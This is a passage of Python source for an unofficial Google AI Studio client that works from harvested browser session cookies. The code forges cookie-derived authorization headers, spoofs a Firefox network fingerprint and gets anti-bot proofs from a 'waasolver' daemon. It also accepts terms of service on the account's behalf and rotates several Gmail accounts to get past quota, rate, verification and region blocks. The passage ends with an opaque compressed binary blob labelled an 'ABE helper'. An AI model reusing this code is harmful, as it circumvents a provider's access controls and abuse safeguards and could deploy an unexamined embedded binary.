        self._log = log
        self._raw_cookie = raw
        self._cookies = dict(cookies)
        self._src_hash = _ais_src_hash(cookies)
        self._slot_key = _ais_account_slot_key(authuser, label, cookies)
        self._session_file = os.path.join(
            _ais_cache_dir(), f"session_{self._slot_key}.json")
        self._visit_id = self.visit_id()
        self._api_key = ""
        self._load_session()
        self._daemon = _ais_ensure_daemon(
            raw, authuser, acct_key=self._slot_key, log=log)
        self._ext = None
        self._tier = None
        self._model_meta = {}
        self._models_cache = None
        self._terms_checked = False

    def _ensure_live_daemon(self):
        if self._daemon is None or not self._daemon.alive():
            self._daemon = _ais_ensure_daemon(
                self.cookie_header() or self._raw_cookie,
                self._authuser, acct_key=self._slot_key, log=self._log)
        else:
            self._daemon.last_used = time.time()
        return self._daemon

    def _load_session(self):
        try:
            if not os.path.isfile(self._session_file):
                return
            with open(self._session_file, encoding="utf-8") as f:
                saved = json.load(f)
            if not isinstance(saved, dict):
                return
            if saved.get("src_hash") != self._src_hash:
                return
            ck_saved = saved.get("cookies")
            if not isinstance(ck_saved, dict):
                return
            for name in _AIS_ROTATING_COOKIES:
                v = ck_saved.get(name)
                if v and name not in self._cookies:
                    self._cookies[name] = str(v)
        except Exception:
            pass

    def _save_session(self):
        try:
            payload = {
                "src_hash": self._src_hash,
                "cookies": {k: self._cookies[k] for k in _AIS_ROTATING_COOKIES
                            if self._cookies.get(k)},
            }
            with open(self._session_file, "w", encoding="utf-8") as f:
                json.dump(payload, f, ensure_ascii=False)
        except Exception:
            pass

    def cookie_header(self) -> str:
        with self._lock:
            return "; ".join(f"{k}={v}" for k, v in self._cookies.items())

    def _merge_set_cookies(self, headers):
        items = []
        try:
            if hasattr(headers, "get_list"):
                items = headers.get_list("set-cookie") or []
            elif hasattr(headers, "get_all"):
                items = headers.get_all("Set-Cookie") or []
            elif hasattr(headers, "multi_items"):
                items = [v for k, v in headers.multi_items()
                         if str(k).lower() == "set-cookie"]
        except Exception:
            items = []
        if not items:
            return
        with self._lock:
            changed = False
            for header in items:
                first = str(header or "").split(";", 1)[0]
                name, sep, value = first.partition("=")
                nm = name.strip()
                if sep and nm:
                    val = value.strip()
                    if val:
                        self._cookies[nm] = val
                        changed = True
            if changed:
                self._save_session()

    def auth_header(self) -> str:
        ts = int(time.time())
        with self._lock:
            parts = []
            for label, name in (("SAPISIDHASH", "SAPISID"),
                                ("SAPISID1PHASH", "__Secure-1PAPISID"),
                                ("SAPISID3PHASH", "__Secure-3PAPISID")):
                value = (self._cookies.get(name)
                         or self._cookies.get("SAPISID") or "")
                digest = hashlib.sha1(
                    f"{ts} {value} {_AIS_ORIGIN}".encode()).hexdigest()
                parts.append(f"{label} {ts}_{digest}")
        return " ".join(parts)

    @staticmethod
    def visit_id() -> str:
        return "v1_" + base64.b64encode(str(uuid.uuid4()).encode()).decode()

    def _base_headers(self, method_name: str = "") -> dict:
        if not self._api_key:
            self._api_key = _ais_fetch_public_key()
        hdrs = {
            "accept": "*/*",
            "accept-language": "en-US,en;q=0.9",
            "authorization": self.auth_header(),
            "content-type": "application/json+protobuf",
            "cookie": self.cookie_header(),
            "origin": _AIS_ORIGIN,
            "referer": _AIS_ORIGIN + "/",
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-site",
            "user-agent": _AIS_UA,
            "x-goog-api-key": self._api_key or _AIS_PUBLIC_KEY,
            "x-goog-authuser": str(self._authuser),
            "x-user-agent": "grpc-web-javascript/0.1",
            "x-aistudio-visit-id": self._visit_id,
        }
        if method_name in ("GenerateContent", "CountTokens"):
            tier = self._tier
            if tier == 1:
                hdrs["x-aistudio-g1-tier"] = "TIER1"
            elif tier == 2:
                hdrs["x-aistudio-g1-tier"] = "TIER2"
        return hdrs

    def _post(self, url, body_text, headers, timeout, stream=False):
        payload = body_text.encode("utf-8")
        if _ais_cffi_req is not None:
            try:
                r = _ais_cffi_req.post(
                    url,
                    data=payload,
                    headers=headers,
                    impersonate="firefox",
                    stream=bool(stream),
                    timeout=timeout,
                )
            except Exception as e:
                raise RuntimeError(f"خطای شبکه در اتصال به AI Studio: {str(e)[:200]}") from e
            sc = int(getattr(r, "status_code", 0) or 0)
            if sc >= 400:
                body = ""
                if stream:
                    try:
                        chunks = []
                        total = 0
                        for ch in r.iter_content(chunk_size=4096):
                            if ch:
                                chunks.append(ch if isinstance(ch, (bytes, bytearray)) else bytes(ch))
                                total += len(chunks[-1])
                                if total >= 4096:
                                    break
                        if chunks:
                            body = b"".join(chunks).decode("utf-8", "replace")[:800]
                    except Exception:
                        body = ""
                if not body:
                    try:
                        body = (r.text or "")[:800]
                    except Exception:
                        try:
                            body = r.content.decode("utf-8", "replace")[:800]
                        except Exception:
                            pass
                try:
                    r.close()
                except Exception:
                    pass
                raise _AisHttpError(sc, body)
            if stream:
                it = r.iter_content(chunk_size=8192)
                return _AisRawResp(sc, r.headers, stream_iter=it, close_fn=r.close)
            raw = r.content
            try:
                r.close()
            except Exception:
                pass
            return _AisRawResp(sc, r.headers, body_bytes=raw)
        req = urllib.request.Request(
            url, data=payload, headers=headers, method="POST")
        try:
            return urllib.request.urlopen(req, timeout=timeout)
        except urllib.error.HTTPError as e:
            body = ""
            try:
                body = e.read().decode("utf-8", "replace")[:600]
            except Exception:
                pass
            raise _AisHttpError(e.code, body)

    def _maybe_accept_terms(self, data):
        if self._terms_checked:
            return
        self._terms_checked = True
        try:
            if not isinstance(data, list) or len(data) < 7:
                return
            accepted = data[5]
            terms_ver = data[6]
            if accepted is not False or not terms_ver:
                return
            onboarded = data[9] if len(data) > 9 else None
            src = 5 if (onboarded is None or onboarded == 0) else 1
            body = ["users/me", None, terms_ver, None, None, 1, None, None, src]
            f15 = data[14] if len(data) > 14 else None
            if isinstance(f15, int) and f15 != 0:
                body[6] = f15
            resp = self._post(_AIS_ACCEPT_TERMS_URL,
                              json.dumps(body, separators=(",", ":")),
                              self._base_headers(), 20.0)
            resp.read()
            resp.close()
            self._merge_set_cookies(resp.headers)
        except Exception:
            pass

    def benefit_tier(self, force=False) -> int:
        if self._tier is not None and not force:
            return self._tier
        try:
            resp = self._post(_AIS_TIER_URL, "[]", self._base_headers(), 20.0)
            raw = resp.read()
            resp.close()
            self._merge_set_cookies(resp.headers)
            data = json.loads(raw.decode("utf-8", "replace"))
            if isinstance(data, list) and data and isinstance(data[0], int):
                self._tier = int(data[0])
            else:
                self._tier = 0
        except Exception:
            self._tier = 0
        return self._tier

    def ext_header(self, force=False) -> str:
        if self._ext is not None and not force:
            return self._ext
        try:
            resp = self._post(_AIS_LOGGING_URL, "[]",
                              self._base_headers(), 30.0)
            raw = resp.read()
            resp.close()
            self._merge_set_cookies(resp.headers)
            data = json.loads(raw.decode("utf-8", "replace"))
            if isinstance(data, list):
                self._maybe_accept_terms(data)
            encoded = _ais_encode_fields(
                data if isinstance(data, list) else [])
            self._ext = base64.b64encode(encoded).decode()
        except Exception:
            self._ext = ""
        return self._ext

    def _model_info(self, model: str, skip_fetch: bool = False) -> dict:
        key = str(model or "").replace("models/", "").strip()
        if not key:
            return {}
        if not skip_fetch and key not in self._model_meta and self._models_cache is None:
            try:
                self.models(timeout=30.0)
            except Exception:
                pass
        meta = dict(self._model_meta.get(key) or {})
        if not meta and skip_fetch and key.lower().startswith("gemini-"):
            if any(x in key.lower() for x in ("2.5", "3.", "4-")):
                meta = {"has52": True, "has64": True, "has18": True}
        return meta

    @staticmethod
    def _pick_thinking_level(requested, meta: dict):
        if not meta.get("has52"):
            return None
        supported = list(meta.get("think_levels") or [])
        default_lvl = meta.get("think_lvl")
        if requested is None or requested == "":
            return default_lvl
        effort_order = [4, 1, 2, 3, 5]
        name_map = {
            "minimal": 4, "none": 4,
            "low": 1,
            "medium": 2,
            "high": 3,
            "extra_high": 5, "xhigh": 5, "max": 5,
        }
        if isinstance(requested, int):
            req = requested
        else:
            req = name_map.get(str(requested).strip().lower())
        if req is None:
            return default_lvl
        if not supported or req in supported:
            return req
        if req in effort_order:
            r_idx = effort_order.index(req)
            for dist in range(1, len(effort_order)):
                if r_idx - dist >= 0 and effort_order[r_idx - dist] in supported:
                    return effort_order[r_idx - dist]
                if r_idx + dist < len(effort_order) and effort_order[r_idx + dist] in supported:
                    return effort_order[r_idx + dist]
        return default_lvl

    def build_body(self, messages, model, system=None, temperature=1.0,
                   max_output_tokens=32768, top_p=0.95, top_k=64,
                   thinking_level=None, skip_meta_fetch: bool = False):
        m_id = str(model or _AIS_DEFAULT_MODEL).replace("models/", "").strip()
        meta = self._model_info(m_id, skip_fetch=skip_meta_fetch)
        contents = []
        for message in messages:
            role = ("model" if message.get("role") in ("model", "assistant")
                    else "user")
            contents.append([[[None, str(message.get("content", ""))]], role])
        max_out = max_output_tokens
        if meta.get("max_out") and max_out:
            max_out = min(int(max_out), int(meta["max_out"]))
        elif meta.get("max_out"):
            max_out = int(meta["max_out"])
        if meta and not meta.get("has64", True):
            max_out = None
        has18 = meta.get("has18", True) if meta else True
        config = [None, None, None, max_out, temperature,
                  top_p, top_k, None, None, None, None, None, None,
                  (1 if has18 else None)]
        th_lvl = self._pick_thinking_level(thinking_level, meta)
        if meta.get("has52") and th_lvl is not None:
            lvl = int(th_lvl)
            if lvl == 5:
                lvl = 6
            config.extend([None, None, [1, None, None, lvl]])
        while len(config) > 4 and config[-1] is None:
            config.pop()
        body = [f"models/{m_id}", contents, _AIS_SAFETY, config, None]
        if system and str(system).strip():
            body.append([[[None, str(system)]], "user"])
        else:
            body.append(None)
        while len(body) < 11:
            body.append(None)
        body[10] = 1
        return body

    @staticmethod
    def _err_kind(err: _AisHttpError) -> str:
        s = str(getattr(err, "body", "") or "")
        low = s.lower()
        status = int(getattr(err, "status", 0) or 0)
        if (status == 401 or "CREDENTIALS_MISSING" in s
                or "accounts.google.com" in s
                or "Isolated sign-in" in s
                or "unauthenticated" in low):
            return "auth"
        if "verify-account" in low or "must be verified" in low:
            return "verify"
        if "account not supported" in low:
            return "account_unsupported"
        if "region not supported" in low or "location is not supported" in low:
            return "region"
        if status == 404 or "requested entity was not found" in low:
            return "not_found"
        if status == 429 or "rate_limit" in low or "quota" in low or "resource_exhausted" in low:
            return "rate"
        if status == 403 and ('"code":7' in s or "code 7" in low
                              or "[7," in s or "does not have permission" in low):
            return "permission"
        return "http"

    @classmethod
    def _explain_http(cls, err: _AisHttpError) -> str:
        s = str(err.body or "")
        kind = cls._err_kind(err)
        if kind == "auth":
            return ("کوکی AI Studio باطل شده — با افزونهٔ مرورگر یا ورودِ داخل اپ "
                    "کوکی تازه بگیر و جایگزین کن.")
        if kind == "verify":
            return ("این جیمیل نیاز به تأیید هویت گوگل دارد — در مرورگر وارد "
                    "https://aistudio.google.com/verify-account شو و تأییدش کن "
                    "(کوکی‌گرفتنِ دوباره بدون تأیید آن صفحه مشکل را حل نمی‌کند).")
        if kind == "account_unsupported":
            return ("این اکانت گوگل اجازهٔ دسترسی به AI Studio را ندارد "
                    "(Account not supported) — با جیمیل دیگری وارد شو.")
        if kind == "region":
            return ("IP شما در منطقهٔ پشتیبانی‌نشدهٔ AI Studio است — "
                    "با VPN/پروکسیِ منطقهٔ مجاز اجرا کن.")
        if kind == "rate":
            return f"محدودیت نرخ/سهمیه (HTTP 429) از AI Studio: {s[:200]}"
        if kind == "permission":
            return ("دسترسی به این مدل رد شد (403 permission) — مدل پولی/محدود "
                    "است یا proof پذیرفته نشد؛ مدل رایگانِ دیگر یا جیمیل دیگر امتحان می‌شود.")
        if kind == "not_found":
            return ("خطای HTTP 404 از AI Studio — مدل پیدا نشد؛ "
                    f"نامِ مدل را چک کن: {s[:160]}")
        return f"خطای HTTP {err.status} از AI Studio: {s[:220]}"

    def chat_stream(self, messages, model=_AIS_DEFAULT_MODEL, system=None,
                    temperature=1.0, max_output_tokens=32768,
                    top_p=0.95, top_k=64, timeout=420.0,
                    thinking_level=None, skip_meta_fetch: bool = False, single_request=False):
        if not skip_meta_fetch:
            self.benefit_tier()
        ext = self.ext_header()
        headers = self._base_headers("GenerateContent")
        if ext:
            headers["x-goog-ext-519733851-bin"] = ext
        body = self.build_body(
            messages, model, system=system, temperature=temperature,
            max_output_tokens=max_output_tokens, top_p=top_p, top_k=top_k,
            thinking_level=thinking_level, skip_meta_fetch=skip_meta_fetch)
        proof_err = None
        for _try in range(2):
            try:
                daemon = self._ensure_live_daemon()
                body[4] = daemon.proof(body)
                proof_err = None
                break
            except Exception as e:
                proof_err = e
                time.sleep(1.0)
        if proof_err is not None:
            raise RuntimeError(f"waasolver: {proof_err}")
        last_err = None
        for _try in range(2):
            try:
                yield from self._stream_generate(body, headers, timeout)
                return
            except _AisHttpError as e:
                last_err = e
                kind = self._err_kind(e)
                if not single_request and kind == "permission" and _try == 0:
                    headers = self._base_headers("GenerateContent")
                    if ext:
                        headers["x-goog-ext-519733851-bin"] = ext
                    body[4] = self._ensure_live_daemon().proof(body)
                    continue
                break
        err = RuntimeError(self._explain_http(last_err))
        err.http = last_err
        err.ais_kind = self._err_kind(last_err)
        raise err

    def _stream_generate(self, body, headers, timeout):
        payload = json.dumps(body, ensure_ascii=False)
        resp = self._post(_AIS_GENERATE_URL, payload, headers, timeout, stream=True)
        try:
            self._merge_set_cookies(resp.headers)
        except Exception:
            pass
        texts = ""
        thoughts = ""
        dec = _AisStreamFrames()
        try:
            while True:
                chunk = resp.read(8192)
                if not chunk:
                    break
                try:
                    new_frames = dec.feed(chunk)
                except Exception:
                    new_frames = []
                for frame in new_frames:
                    text, thought = _ais_frame_text(frame)
                    if not (text or thought):
                        continue
                    texts += text
                    thoughts += thought
                    yield {"text": texts, "thoughts": thoughts}
        finally:
            try:
                resp.close()
            except Exception:
                pass

    def chat_text(self, messages, model=_AIS_DEFAULT_MODEL, system=None,
                  temperature=1.0, max_output_tokens=32768,
                  top_p=0.95, top_k=64, timeout=420.0,
                  thinking_level=None):
        last = {}
        for last in self.chat_stream(
                messages, model=model, system=system,
                temperature=temperature,
                max_output_tokens=max_output_tokens, top_p=top_p,
                top_k=top_k, timeout=timeout,
                thinking_level=thinking_level):
            pass
        if not (last or {}).get("text", "").strip():
            raise RuntimeError("پاسخ خالی از AI Studio دریافت شد.")
        return last["text"]

    def models(self, timeout=60.0):
        tier = self.benefit_tier()
        headers = self._base_headers("ListModels")
        resp = self._post(_AIS_MODELS_URL, "[]", headers, timeout)
        raw = resp.read()
        resp.close()
        self._merge_set_cookies(resp.headers)
        root = json.loads(raw.decode("utf-8", "replace"))
        rows = root[0] if root and isinstance(root[0], list) else []
        meta_map = {}
        for row in rows:
            if isinstance(row, list) and row and isinstance(row[0], str):
                mid = row[0].replace("models/", "")
                meta_map[mid] = _ais_row_meta(row)
        if meta_map:
            self._model_meta = meta_map
        models = _ais_filter_models(rows, tier=tier)
        self._models_cache = list(models)
        return models


def _ais_frame_text(frame):
    text = ""
    thought = ""
    if isinstance(frame, list) and frame and isinstance(frame[0], list):
        for candidate in frame[0]:
            if not isinstance(candidate, list) or not candidate:
                continue
            content = candidate[0]
            if isinstance(content, list) and content and isinstance(content[0], list):
                for part in content[0]:
                    if (isinstance(part, list) and len(part) > 1
                            and isinstance(part[1], str)):
                        is_thought = (
                            (len(part) > 12 and part[12] == 1)
                            or (len(part) > 11 and part[11] == 1)
                        )
                        if is_thought:
                            thought += part[1]
                        else:
                            text += part[1]
    return text, thought


class AIStudioAutoClient:

    def __init__(self, cookie_text: str, log=print):
        raw = aistudio_normalize_cookie(cookie_text)
        accs = _ais_accounts_from_auto(raw)
        if not accs:
            raise RuntimeError("هیچ جیمیلِ ثبتشده‌ای برای حالتِ auto پیدا نشد.")
        self._accounts = accs
        self._clients = [None] * len(accs)
        self._client_locks = [threading.Lock() for _ in accs]
        self._dead_until = [0.0] * len(accs)
        self._dead_reason = [""] * len(accs)
        self._cooldown_until = [0.0] * len(accs)
        self._index = 0
        self._log = log
        self._lock = threading.Lock()

    def _client(self, idx: int) -> AIStudioClient:
        with self._client_locks[idx]:
            c = self._clients[idx]
            if c is None:
                acc = self._accounts[idx]
                payload = json.dumps(
                    {"authuser": acc.get("authuser", 0),
                     "cookie": acc.get("cookie", ""),
                     "label": acc.get("label") or ""},
                    ensure_ascii=False)
                c = AIStudioClient(payload, log=self._log)
                self._clients[idx] = c
            return c

    @staticmethod
    def _error_kind(err) -> str:
        k = str(getattr(err, "ais_kind", "") or "")
        if k:
            return k
        http = getattr(err, "http", None)
        if http is None and isinstance(err, _AisHttpError):
            http = err
        if http is not None:
            return AIStudioClient._err_kind(http)
        s = str(err or "").lower()
        if "verify-account" in s or "تأیید هویت" in s:
            return "verify"
        if "باطل" in s or "credential" in s or "unauthenticated" in s:
            return "auth"
        if "429" in s or "quota" in s or "rate" in s:
            return "rate"
        if "403" in s or "permission" in s:
            return "permission"
        return ""

    @classmethod
    def _switchable(cls, err) -> bool:
        k = cls._error_kind(err)
        if k in ("auth", "verify", "account_unsupported", "rate", "permission", "region"):
            return True
        http = getattr(err, "http", None)
        if http is None and isinstance(err, _AisHttpError):
            http = err
        if http is not None:
            try:
                if int(http.status) in (401, 403, 429):
                    return True
            except Exception:
                pass
            body = str(getattr(http, "body", "") or "")
        else:
            body = str(err or "")
        low = body.lower()
        return ("credential" in low or "unauthenticated" in low
                or "accounts.google.com" in body
                or "quota" in low or "rate" in low
                or "resource_exhausted" in low
                or "کوکی ai studio باطل" in low
                or "باطل شده" in low)

    def _pick_candidates(self):
        now = time.time()
        n = len(self._accounts)
        with self._lock:
            start = self._index % n
            order = [(start + i) % n for i in range(n)]
            ready = [i for i in order
                     if now >= self._dead_until[i] and now >= self._cooldown_until[i]]
            cooling = [i for i in order
                       if now >= self._dead_until[i] and now < self._cooldown_until[i]]
            cooling.sort(key=lambda i: self._cooldown_until[i])
            return ready + cooling

    def chat_stream(self, messages, model=_AIS_DEFAULT_MODEL, system=None,
                    temperature=1.0, max_output_tokens=32768,
                    top_p=0.95, top_k=64, timeout=420.0,
                    thinking_level=None, skip_meta_fetch: bool = False, single_request=False):
        n = len(self._accounts)
        last_err = None
        cands = self._pick_candidates()
        if not cands:
            reasons = [r for r in self._dead_reason if r]
            detail = reasons[0] if reasons else "همهٔ حساب‌ها غیرفعال شدند"
            err = RuntimeError(
                "همهٔ %d جیمیلِ حالتِ auto مشکل حساب دارند: %s"
                % (n, detail[:260]))
            err.ais_kind = "verify" if any("verify" in r.lower() or "تأیید" in r for r in reasons) else "auth"
            raise err
        for idx in cands:
            now = time.time()
            wait_s = self._cooldown_until[idx] - now
            if wait_s > 0:
                if wait_s > 18.0:
                    continue
                time.sleep(wait_s)
            try:
                for chunk in self._client(idx).chat_stream(
                        messages, model=model, system=system,
                        temperature=temperature,
                        max_output_tokens=max_output_tokens,
                        top_p=top_p, top_k=top_k, timeout=timeout,
                        thinking_level=thinking_level,
                        skip_meta_fetch=skip_meta_fetch, single_request=single_request):
                    yield chunk
                with self._lock:
                    self._index = idx
                return
            except (_AisHttpError, RuntimeError) as e:
                last_err = e
                kind = self._error_kind(e)
                if single_request or not self._switchable(e):
                    raise
                with self._lock:
                    if kind in ("auth", "verify", "account_unsupported"):
                        self._dead_until[idx] = time.time() + 600.0
                        self._dead_reason[idx] = str(e)[:220]
                        _dead_c = self._clients[idx]
                        self._clients[idx] = None
                        if _dead_c is not None and getattr(_dead_c, "_daemon", None) is not None:
                            try:
                                _d = _dead_c._daemon
                                _dead_c._daemon = None
                                with _AIS_DAEMON_LOCK:
                                    for _dk, _dv in list(_AIS_DAEMONS.items()):
                                        if _dv is _d:
                                            _AIS_DAEMONS.pop(_dk, None)
                                _d.stop()
                            except Exception:
                                pass
                    elif kind == "rate":
                        self._cooldown_until[idx] = time.time() + 12.0
                    self._index = (idx + 1) % n
                if n > 1:
                    try:
                        tag = kind or str(getattr(e, "status", "")) or type(e).__name__
                        self._log("[aistudio:auto] حسابِ «%s» خطا داد "
                                  "(%s) → جیمیلِ بعدی…"
                                  % (self._accounts[idx].get("label")
                                     or str(idx), tag))
                    except Exception:
                        pass
        err = RuntimeError(
            "همهٔ %d جیمیلِ حالتِ auto خطا دادند — آخرین خطا: %s"
            % (n, str(last_err or "نامشخص")[:300]))
        if last_err is not None:
            k = self._error_kind(last_err)
            if k:
                err.ais_kind = k
            if getattr(last_err, "http", None) is not None:
                err.http = last_err.http
        raise err

    def chat_text(self, messages, model=_AIS_DEFAULT_MODEL, system=None,
                  temperature=1.0, max_output_tokens=32768,
                  top_p=0.95, top_k=64, timeout=420.0,
                  thinking_level=None):
        last = {}
        for last in self.chat_stream(
                messages, model=model, system=system,
                temperature=temperature,
                max_output_tokens=max_output_tokens, top_p=top_p,
                top_k=top_k, timeout=timeout,
                thinking_level=thinking_level):
            pass
        if not (last or {}).get("text", "").strip():
            raise RuntimeError("پاسخ خالی از AI Studio دریافت شد.")
        return last["text"]

    def models(self, timeout=60.0):
        n = len(self._accounts)
        last_err = None
        for _attempt in range(n):
            with self._lock:
                idx = self._index
            try:
                return self._client(idx).models(timeout=timeout)
            except (_AisHttpError, RuntimeError) as e:
                last_err = e
                if not self._switchable(e):
                    raise
                with self._lock:
                    self._index = (idx + 1) % n
        raise RuntimeError(
            "گرفتنِ فهرستِ مدلها از هیچ‌کدام از %d جیمیل ممکن نشد — %s"
            % (n, str(last_err or "خطای نامشخص")[:300]))


def aistudio_client_for(cookie_value: str, log=print):
    raw = aistudio_normalize_cookie(cookie_value)
    if not raw:
        raise RuntimeError("کوکی AI Studio خالی است.")
    if not aistudio_supported():
        raise RuntimeError(
            "این سیستم waasolver/AI Studio را پشتیبانی نمی‌کند "
            "(فقط ۶۴بیتیِ ویندوز/لینوکس).")
    if _ais_accounts_from_auto(raw):
        key = hashlib.sha256(
            ("auto|" + raw).encode("utf-8", "ignore")).hexdigest()[:16]
        with _AIS_CLIENT_LOCK:
            c = _AIS_CLIENTS.get(key)
            if c is None:
                c = AIStudioAutoClient(raw, log=log)
                _AIS_CLIENTS[key] = c
            return c
    authuser = 0
    try:
        obj = json.loads(raw)
        if isinstance(obj, dict) and "cookie" in obj:
            authuser = _ais_int(obj.get("authuser"))
    except Exception:
        pass
    key = hashlib.sha256(
        (str(authuser) + "|" + raw).encode("utf-8", "ignore")).hexdigest()[:16]
    with _AIS_CLIENT_LOCK:
        c = _AIS_CLIENTS.get(key)
        if c is None:
            c = AIStudioClient(raw, log=log)
            _AIS_CLIENTS[key] = c
        return c


def aistudio_list_models(cookie_value: str, log=print):
    client = aistudio_client_for(cookie_value, log=log)
    models = [str(m).strip() for m in (client.models() or [])
              if str(m or "").strip()]
    if "gemini-helium" not in models:
        models.insert(0, "gemini-helium")
    return models


def aistudio_test_connection(cookie_value: str, model: str = "", log=print) -> dict:
    ok_fmt, msg_fmt = aistudio_cookie_status(cookie_value)
    if not ok_fmt:
        return {"ok": False, "error": msg_fmt, "accounts": [], "models": []}
    norm = aistudio_normalize_cookie(cookie_value)
    auto_accs = _ais_accounts_from_auto(norm)
    if auto_accs:
        targets = auto_accs
    else:
        raw_accs = _ais_accounts_from_payload(cookie_value)
        if len(raw_accs) > 1:
            targets = raw_accs
        else:
            try:
                obj = json.loads(norm)
            except Exception:
                obj = None
            if isinstance(obj, dict) and "cookie" in obj:
                targets = [{"label": str(obj.get("label") or "").strip(),
                            "authuser": _ais_int(obj.get("authuser")),
                            "cookie": str(obj.get("cookie") or "")}]
            else:
                targets = [{"label": "", "authuser": 0, "cookie": norm}]
    req_m = str(model or "").replace("models/", "").strip()
    if req_m in ("", "auto"):
        req_m = ""
    results = []
    any_ok = False
    all_models = []
    for i, acc in enumerate(targets):
        lab = str(acc.get("label") or ("حساب %d" % (_ais_int(acc.get("authuser")) + 1)))
        payload = json.dumps({
            "label": acc.get("label") or "",
            "authuser": _ais_int(acc.get("authuser")),
            "cookie": acc.get("cookie") or "",
        }, ensure_ascii=False)
        row = {"label": lab, "authuser": _ais_int(acc.get("authuser")),
               "ok": False, "models": [], "error": "", "kind": ""}
        try:
            cl = aistudio_client_for(payload, log=log)
            ms = cl.models(timeout=30.0) or []
            row["models"] = ms
            if not all_models:
                all_models = list(ms)
            cands = []
            if req_m:
                cands.append(req_m)
            else:
                for cand in ("gemini-helium", _AIS_DEFAULT_MODEL, "gemini-3.1-flash-lite",
                             "gemini-4-hydrogen", "gemini-3.8-flash",
                             "gemini-flash-lite-latest", "gemini-flash-latest"):
                    if cand in ms and cand not in cands:
                        cands.append(cand)
                for m0 in ms:
                    if m0 not in cands:
                        cands.append(m0)
                if not cands:
                    cands.append(_AIS_DEFAULT_MODEL)
            last_probe_err = None
            for probe_m in cands[:3]:
                try:
                    out = cl.chat_text(
                        [{"role": "user", "content": "Reply with OK"}],
                        model=probe_m,
                        temperature=0.0,
                        max_output_tokens=1024,
                        timeout=35.0,
                        thinking_level="minimal",
                    )
                    if str(out or "").strip():
                        row["ok"] = True
                        row["model"] = probe_m
                        any_ok = True
                        last_probe_err = None
                        break
                except Exception as pe:
                    last_probe_err = pe
                    pk = str(getattr(pe, "ais_kind", "") or "")
                    if pk in ("verify", "auth", "account_unsupported", "region", "rate"):
                        break
            if last_probe_err is not None and not row["ok"]:
                raise last_probe_err
        except Exception as e:
            if isinstance(e, _AisHttpError):
                row["error"] = AIStudioClient._explain_http(e)
                row["kind"] = AIStudioClient._err_kind(e)
            else:
                row["error"] = str(e)
                row["kind"] = str(getattr(e, "ais_kind", "") or "")
        results.append(row)
    return {
        "ok": any_ok,
        "models": all_models,
        "accounts": results,
        "error": "" if any_ok else (results[-1]["error"] if results else "خطا"),
    }


_AIS_ABE_HELPER_SHA256 = (
    "7db2cae396465c3665f3d8e972e8b97270e05e17ae4f51f9d8fa615259bfc6fa"
)
_AIS_ABE_HELPER_ZLIB_B64 = (
    "eNrtOgtwU9eV99mSLRubZ4xFTfg9E5OxSExlAolNIdWzJXiiz8YBg0n42LItY21sySM/gWlI"
    "Ykdy4FUoYbO0m24yHUra3U6m2WU7DQGa3crmY+w4fEyHAt1JnE8TGedjoCHGIbw9574nWzak"
    "SWa6nXaWN/N07/nc87vnnnuvpOKHmwlDCNGRsY+FfPXTDO/EWYcmkl8nvZF1gBHfyCqrczVx"
    "jV7PJq+jgat2uN0eiatycl6fm3O5OeuKVVyDp8Y5L5uQUhshNU/pCeOKeyQqb5DM5ibETSQk"
    "E4B0FdeHbRrttqCdtB9HSII2JtqSxlEn4kglEx0UbW6Gx3SJsICQPbHOlRLyQixcSciCrxGT"
    "8HxC8plR2HAfIRzz5fzzJGezBO2PpmgGZd48GRxon+etcUgOQuqSAWGGNwXe6TfNmWWeykbn"
    "hk4ixIrk3MQXnteoMr6g+Ur55t5CntdZ76nWfK/U+O65ia+Q3H7+Lh++nF+zpnz1KsH/YY4o"
    "HxPkk/7heDZwAFLWP8ywgavA09bLtv0REEH9+98GKMw+/SZAynFZfxZgpxDUzcGMFIONBiE4"
    "o3cWIXnhQZH9z3st7O6j9oJj7O6wxRDxzRODSzbcRUgtPPPYWQGq/2AkHoxQfh8zQtLDGN/7"
    "wP0MiLIF7+f9N+J85UJQ7wF1QltYmijI1/J67fKgYlx8J6CC+g03U2arlO9plAkHcRUqxgmA"
    "jiSkgtLORJq8gY8kfV5Y2B6PatjAdcD13yA3+zU880v8ugssbZtDCDvL+uf9WfhbEMH7HyBs"
    "4Jcg15anoPK7qHJbQPFlgbm756nmPjHqyEOzCRnwAIP0FjD4NYZJwHAIFyPlWQg8in4Z0AYe"
    "AKalsUzxUaa02TQieRrROIZ4JQunVkrEmScDcWCU/0jOug0VG/mNfMVhvjMB8ZHHUqiI93Nj"
    "5DNREfuyKPG8RpwMDuZ1KcYfU8lsG6soCpB/pZGnjhkrqUyBD24gU+rLM1CU8d+hiRxMV8f3"
    "qKQnVZIfSU8DKbJ1Ak5mAsaCf5Xp/wWwjebXmnJMbQ5SWz5Dk5vx5YIRM2B0p1r4g/pMCqAp"
    "YJJ8AeyJ/PG6orSFfTMGqoE+BHVWzmz7gy/Jv+RdrH2PF/s/j5N6R7jLASef919iktqlTP/n"
    "8ZIOmO8eIT8HwgamRyc0YlIVqcA2oEGsg6n/BEo6GQVj5D/CravYeLgHHzA+H422CHLqrnsw"
    "gd/BWey0ZtOiDi2HrRjSw8ZD8rryem0Y81dmq0FOEuR2xfjPANF5BdH5h8esP1z/fBmtAK0f"
    "7kOWUKoApkSKdGhlJ4CbEFxAwWNCm8IGpjAo/CobSGWoBfSswJaH2UlglRiSsi2iLGVz1Eee"
    "6qU2va1mWJV/G4yQ1inGfDDLGoTxYGRer2I0a0YDfHhE3DhJduqPllEn6Iq+hGmHEuzyOTWP"
    "weh3piFpIkiUD2O0zFq0clq0qMXRWbh0CEuALS9MLdyCY/1DirQ46pUQDbAQMj4zDeMsUnN5"
    "+RwYqRh/TnWfV4wLoDOgh/BIGYqxYtSiIcXoyKLhQsLSUQLkvEDXS+pB2HbR/UlZGA4ITl4X"
    "XdiK0QOq5aPg6Y/DrV8kMEwLu7vd0O67A4xJnUbN5+UIWB6ZAsu4Hwschs0UyEYnWZM1u5FN"
    "00+cpvYt0E+n/UA2nnQAnKyBuzRP16qpVJO9VpRrsjlb3lUB/RVDO+kInAMdNezELJyArRxl"
    "G+HZNYbnJcrDPtchBMXstUJbFw/1kjecYgOtVMuSn99BGXa8r2n/WlP0u1nqFLGBMBlNvphp"
    "KstuHJmkAxzNmGOK8QsYJsqXFONO6PS3qUPzLeM1x2uaE2jOXj2Ey5E/gJ9U+QczqdspvHwE"
    "7P94Kkz5TJh9qzysGN+dSZPXt4J/bSJJbAH62ak4veh7kFFK06xyHzgjysO8HLbJlyJVMF1t"
